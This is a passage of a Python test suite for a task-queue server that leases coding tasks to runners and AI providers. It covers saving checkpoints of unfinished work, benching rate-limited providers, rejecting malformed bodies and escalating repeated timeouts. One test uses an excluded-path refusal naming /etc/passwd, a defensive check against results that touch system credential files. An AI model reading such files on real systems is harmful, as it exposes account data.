    def test_a_broken_notes_folder_never_costs_the_task(self):
        self.notes_home.mkdir(parents=True, exist_ok=True)
        (self.notes_home / "notes").write_text("not a directory\n")
        self.assertEqual(self.submit()[0], 201)
        lease = self.lease()
        self.assertEqual(lease["kind"], "worker")
        self.assertNotIn("notes", lease)


class CheckpointServerTest(ServerTest):
    """POST /v1/attempts/<id>/checkpoint: unfinished work is kept, and it never
    leaves the queue as if it were finished."""

    PATCH = b"diff --git a/x b/x\n+half the work\n"
    DIGEST = hashlib.sha256(PATCH).hexdigest()

    def lease(self, token=None, providers=None):
        code, lease = self.srv.call("POST", "/v1/lease", token or self.VM,
                                    {"providers": providers or ["codex"]})
        self.assertEqual(code, 200)
        return lease

    def checkpoint_body(self, **extra):
        body = {"patch_b64": base64.b64encode(self.PATCH).decode(),
                "digest": self.DIGEST, "tree_id": TREE}
        body.update(extra)
        return body

    def checkpoint(self, attempt_id, token=None, **extra):
        return self.srv.call("POST", f"/v1/attempts/{attempt_id}/checkpoint",
                             token or self.VM, self.checkpoint_body(**extra))

    def next_run(self):
        code, lease = self.srv.call("POST", "/v1/lease", self.VIVO,
                                    {"providers": ["claude"]})
        self.assertEqual(code, 200)
        return lease

    def test_checkpoint_keeps_the_work_and_returns_to_the_queue(self):
        self.submit()
        w = self.lease()
        code, answer = self.checkpoint(w["attempt_id"], report="half the work",
                                       reason="timeout", exit_code=124)
        self.assertEqual(code, 200)
        self.assertEqual((answer["status"], answer["checkpoint_count"]), ("queued", 1))
        t = self.task("x")
        self.assertEqual((t["status"], t["has_checkpoint"], t["checkpoint_count"]),
                         ("queued", True, 1))
        self.assertEqual((t["checkpoint_reason"], t["checkpoint_runner"],
                          t["checkpoint_provider"]), ("timeout", "vm", "codex"))
        self.assertEqual(t["attempts"][0]["status"], "checkpointed")
        self.assertEqual(t["revisions"], 0)

    def test_the_next_run_on_another_runner_and_provider_gets_the_checkpoint(self):
        self.submit()
        w = self.lease()
        self.assertEqual(self.checkpoint(w["attempt_id"], report="half the work",
                                         reason="timeout")[0], 200)
        lease = self.next_run()
        self.assertEqual(lease["provider"], "claude")
        self.assertEqual(lease["checkpoint_patch_b64"],
                         base64.b64encode(self.PATCH).decode())
        self.assertEqual((lease["checkpoint_tree_id"], lease["checkpoint_digest"]),
                         (TREE, self.DIGEST))
        self.assertEqual((lease["checkpoint_report"], lease["checkpoint_reason"],
                          lease["checkpoint_count"]), ("half the work", "timeout", 1))
        self.assertEqual((lease["checkpoint_runner"], lease["checkpoint_provider"]),
                         ("vm", "codex"))

    def test_a_second_empty_checkpoint_keeps_the_stored_patch(self):
        self.submit()
        first = self.lease()
        self.assertEqual(self.checkpoint(first["attempt_id"], report="first part")[0], 200)
        second = self.next_run()
        code, _ = self.srv.call("POST", f"/v1/attempts/{second['attempt_id']}/checkpoint",
                                self.VIVO, {"report": "second part", "reason": "outage"})
        self.assertEqual(code, 200)
        lease = self.lease()
        self.assertEqual(lease["checkpoint_patch_b64"],
                         base64.b64encode(self.PATCH).decode())
        self.assertEqual(lease["checkpoint_tree_id"], TREE)
        self.assertEqual(lease["checkpoint_report"], "first part\n---\nsecond part")

    def test_checkpoint_benches_the_provider_when_it_says_so(self):
        self.submit()
        w = self.lease()
        until = time.time() + 600
        code, answer = self.checkpoint(w["attempt_id"], reason="usage limit",
                                       report="up to here", bench_until=until)
        self.assertEqual((code, answer["attempt_status"]), (200, "limited"))
        code, benches = self.srv.call("GET", "/v1/benches", self.ACT)
        self.assertEqual(benches["benches"], {"codex": until})
        t = self.task("x")
        self.assertEqual((t["status"], t["attempts"][0]["status"]),
                         ("queued", "limited"))

    def test_checkpoint_rejects_bad_bodies(self):
        self.submit()
        w = self.lease()
        aid = w["attempt_id"]
        path = f"/v1/attempts/{aid}/checkpoint"
        good = self.checkpoint_body()
        for bad in ({"patch_b64": "not base64!!", "digest": self.DIGEST, "tree_id": TREE},
                    {"patch_b64": good["patch_b64"][:-2], "digest": self.DIGEST,
                     "tree_id": TREE},                     # not canonical base64
                    dict(good, digest="0" * 64),            # digest does not match
                    dict(good, digest="not-hex"),
                    dict(good, tree_id="nope"),
                    {"report": 42},
                    {"reason": None},
                    {"exit_code": "124"},
                    {"exit_code": True},
                    {"dropped_files": "debug.log"},
                    {"bench_until": 0},
                    {"bench_until": -5},
                    {"bench_until": time.time() - 10},
                    {"bench_until": 10 ** 400},             # huge int: 400, never 500
                    {"until": time.time() + 60}):           # /limit's spelling
            with self.subTest(bad=list(bad)[:2]):
                code, _ = self.srv.call("POST", path, self.VM, bad)
                self.assertEqual(code, 400)
        self.assertEqual(self.task("x")["status"], "running")
        self.assertFalse(self.task("x")["has_checkpoint"])

    def test_a_checkpoint_from_another_runner_is_a_conflict(self):
        self.submit()
        w = self.lease()
        code, _ = self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/checkpoint",
                                self.VIVO, {"report": "not mine"})
        self.assertEqual(code, 409)
        self.assertFalse(self.task("x")["has_checkpoint"])

    def test_limit_with_a_partial_result_keeps_it_and_benches(self):
        self.submit()
        w = self.lease()
        until = time.time() + 600
        body = self.checkpoint_body(until=until, report="half the work",
                                    reason="usage limit")
        code, _ = self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/limit",
                                self.VM, body)
        self.assertEqual(code, 200)
        t = self.task("x")
        self.assertEqual((t["status"], t["has_checkpoint"]), ("queued", True))
        self.assertEqual(t["attempts"][0]["status"], "limited")
        code, benches = self.srv.call("GET", "/v1/benches", self.ACT)
        self.assertEqual(benches["benches"], {"codex": until})
        # the next run (on a provider that is not benched) is handed the work
        code, nxt = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        self.assertEqual(code, 200)
        self.assertEqual(nxt["checkpoint_report"], "half the work")
        self.assertEqual(nxt["checkpoint_patch_b64"],
                         base64.b64encode(self.PATCH).decode())

    def test_limit_rejects_conflicting_and_unknown_keys(self):
        self.submit()
        w = self.lease()
        path = f"/v1/attempts/{w['attempt_id']}/limit"
        until = time.time() + 600
        for bad in ({"until": until, "bench_until": until},
                    {"until": until, "nope": 1},
                    {"until": 10 ** 400},
                    {"until": "soon"},
                    {"until": True}):
            with self.subTest(bad=list(bad)):
                self.assertEqual(self.srv.call("POST", path, self.VM, bad)[0], 400)
        self.assertEqual(self.task("x")["status"], "running")

    def test_limit_refuses_a_deadline_that_is_not_in_the_future(self):
        self.submit()
        w = self.lease()
        path = f"/v1/attempts/{w['attempt_id']}/limit"
        before = self.task("x")["attempts"][0]["status"]
        for bad in ({"until": 0},
                    {"until": -5},
                    {"until": 0.0},
                    {"until": time.time() - 10},
                    {"until": float("inf")},
                    {"until": None},
                    dict(self.checkpoint_body(report="half the work"), until=0),
                    dict(self.checkpoint_body(report="half the work"), until=-5),
                    dict(self.checkpoint_body(report="half the work"),
                         until=time.time() - 10)):
            with self.subTest(bad=list(bad)):
                # 400, never a 200 that benches nothing while requeueing.
                self.assertEqual(self.srv.call("POST", path, self.VM, bad)[0], 400)
        t = self.task("x")
        self.assertEqual((t["status"], t["attempts"][0]["status"]), ("running", before))
        self.assertFalse(t["has_checkpoint"])
        code, benches = self.srv.call("GET", "/v1/benches", self.ACT)
        self.assertEqual((code, benches["benches"]), (200, {}))

    def test_an_incomplete_result_never_reaches_review(self):
        self.submit()
        w = self.lease()
        code, answer = self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/result",
                                     self.VM, self.result_body(patch=b"", exit_code=124))
        self.assertEqual((code, answer), (200, {"status": "escalated"}))
        t = self.task("x")
        self.assertEqual((t["status"], t["has_checkpoint"]), ("escalated", True))
        self.assertEqual(t["checkpoint_reason"], "timeout")

    def test_an_incomplete_report_task_never_lands_as_done(self):
        self.submit(mode="report")
        w = self.lease()
        body = self.result_body(patch=b"", incomplete=True,
                                incomplete_reason="credits ran out", report="so far")
        code, answer = self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/result",
                                     self.VM, body)
        self.assertEqual((code, answer), (200, {"status": "queued"}))
        t = self.task("x")
        self.assertEqual((t["status"], t["report"], t["has_checkpoint"]),
                         ("queued", "", True))
        self.assertEqual(t["checkpoint_reason"], "credits ran out")

    def test_a_clean_result_still_finishes_and_clears_the_checkpoint(self):
        self.submit()
        w = self.lease()
        self.assertEqual(self.checkpoint(w["attempt_id"], report="half")[0], 200)
        nxt = self.next_run()
        code, answer = self.srv.call("POST", f"/v1/attempts/{nxt['attempt_id']}/result",
                                     self.VIVO, self.result_body())
        self.assertEqual((code, answer), (200, {"status": "review_pending"}))
        t = self.task("x")
        self.assertEqual((t["status"], t["has_checkpoint"]), ("review_pending", False))

    def test_queue_client_checkpoint_attempt(self):
        self.submit()
        w = self.lease()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        token_file = Path(tmp.name) / "runner.token"
        token_file.write_text(self.VM + "\n")
        os.chmod(token_file, 0o600)
        client = queue_client.QueueClient(self.srv.base, str(token_file))
        answer = client.checkpoint_attempt(w["attempt_id"], patch=self.PATCH,
                                           tree_id=TREE, report="half the work",
                                           reason="timeout", exit_code=124)
        self.assertEqual((answer["status"], answer["checkpoint_count"]), ("queued", 1))
        self.assertEqual(self.task("x")["status"], "queued")
        lease = self.next_run()
        self.assertEqual(lease["checkpoint_patch_b64"],
                         base64.b64encode(self.PATCH).decode())
        self.assertEqual(lease["checkpoint_digest"], self.DIGEST)

    def test_first_timeout_with_progress_queues_second_escalates_over_http(self):
        patch2 = b"diff --git a/x b/x\n+more work\n"
        self.submit()
        w1 = self.lease()
        code, ans1 = self.srv.call(
            "POST", f"/v1/attempts/{w1['attempt_id']}/result",
            self.VM, self.result_body(patch=self.PATCH, exit_code=124,
                                      report="step 1"),
        )
        self.assertEqual((code, ans1), (200, {"status": "queued"}))
        w2 = self.next_run()
        code, ans2 = self.srv.call(
            "POST", f"/v1/attempts/{w2['attempt_id']}/result",
            self.VIVO, self.result_body(patch=patch2, tree_id="c" * 40,
                                        exit_code=124, report="step 2"),
        )
        self.assertEqual((code, ans2), (200, {"status": "escalated"}))
        t = self.task("x")
        self.assertEqual(t["status"], "escalated")
        self.assertIn("came back again without finishing", t["last_feedback"])
        # Requeue delivers the saved work intact.
        self.assertEqual(
            self.srv.call("POST", "/v1/actions", self.ACT,
                          {"action": "requeue", "task_id": "x"})[0], 200,
        )
        w3 = self.lease()
        self.assertEqual(w3["checkpoint_patch_b64"],
                         base64.b64encode(patch2).decode())
        self.assertEqual(w3["checkpoint_report"], "step 1\n---\nstep 2")

    def test_no_progress_timeout_escalates_and_requeue_escalates_on_next_timeout(self):
        self.submit()
        w1 = self.lease()
        code, ans1 = self.srv.call(
            "POST", f"/v1/attempts/{w1['attempt_id']}/result",
            self.VM, self.result_body(patch=b"", exit_code=124),
        )
        self.assertEqual((code, ans1), (200, {"status": "escalated"}))
        self.assertIn("added nothing new to saved work", self.task("x")["last_feedback"])
        self.assertEqual(
            self.srv.call("POST", "/v1/actions", self.ACT,
                          {"action": "requeue", "task_id": "x"})[0], 200,
        )
        w2 = self.lease()
        code, ans2 = self.srv.call(
            "POST", f"/v1/attempts/{w2['attempt_id']}/result",
            self.VM, self.result_body(patch=self.PATCH, exit_code=124, report="new work"),
        )
        self.assertEqual((code, ans2), (200, {"status": "escalated"}))
        self.assertIn("came back again without finishing", self.task("x")["last_feedback"])

    def test_infra_checkpoints_stay_queued_without_progress_over_http(self):
        self.submit()
        for reason in ("quota_limit", "runner_shutdown", "lease_expired", "runner_crash"):
            w = self.lease()
            code, ans = self.srv.call(
                "POST", f"/v1/attempts/{w['attempt_id']}/checkpoint",
                self.VM, {"reason": reason},
            )
            self.assertEqual((code, ans["status"]), (200, "queued"))

    def test_refused_wins_over_timeout_over_http(self):
        self.submit()
        w = self.lease()
        code, ans = self.srv.call(
            "POST", f"/v1/attempts/{w['attempt_id']}/result",
            self.VM, self.result_body(patch=self.PATCH, exit_code=124,
                                      refused="excluded path /etc/passwd"),
        )
        self.assertEqual((code, ans), (200, {"status": "escalated"}))
        t = self.task("x")
        self.assertEqual(t["status"], "escalated")
        self.assertEqual(t["last_feedback"], "excluded path /etc/passwd")
        self.assertFalse(t["has_checkpoint"])

    def test_redo_checkpoint_delivers_review_feedback_and_requeue_clears_it(self):
        self.submit()
        w = self.lease()
        self.assertEqual(
            self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/result",
                          self.VM, self.result_body())[0], 200,
        )
        code, rev = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        self.assertEqual((code, rev["kind"]), (200, "review"))
        code, ans = self.srv.call(
            "POST", f"/v1/attempts/{rev['attempt_id']}/review", self.VIVO,
            {"verdict": "reject", "reason": "missing boundary check",
             "tree_id": TREE, "digest": hashlib.sha256(b"diff --git a b\n").hexdigest()},
        )
        self.assertEqual((code, ans), (200, {"status": "queued"}))
        # Redo lease checkpoints on quota limit with newer partial patch.
        w1 = self.lease()
        self.assertEqual(w1["review_feedback"], "missing boundary check")
        code, chk = self.checkpoint(w1["attempt_id"], reason="quota_limit",
                                    report="partial fix",
                                    bench_until=time.time() + 600)
        self.assertEqual((code, chk["status"]), (200, "queued"))
        self.assertIn("checkpoint saved", self.task("x")["last_feedback"])
        # Next lease gets both real reviewer feedback and newer checkpoint patch.
        w2 = self.next_run()
        self.assertEqual(w2["review_feedback"], "missing boundary check")
        self.assertEqual(w2["checkpoint_patch_b64"],
                         base64.b64encode(self.PATCH).decode())
        # Timeout without new progress -> escalated; requeue clears review_feedback & patch.
        code, ans = self.srv.call(
            "POST", f"/v1/attempts/{w2['attempt_id']}/result",
            self.VIVO, self.result_body(patch=b"", exit_code=124),
        )
        self.assertEqual((code, ans), (200, {"status": "escalated"}))
        self.assertEqual(
            self.srv.call("POST", "/v1/actions", self.ACT,
                          {"action": "requeue", "task_id": "x"})[0], 200,
        )
        w3 = self.next_run()
        self.assertEqual(w3["revisions"], 1)
        self.assertEqual(w3["review_feedback"], "")
        self.assertNotIn("patch_b64", w3)
        self.assertEqual(w3["checkpoint_patch_b64"],
                         base64.b64encode(self.PATCH).decode())
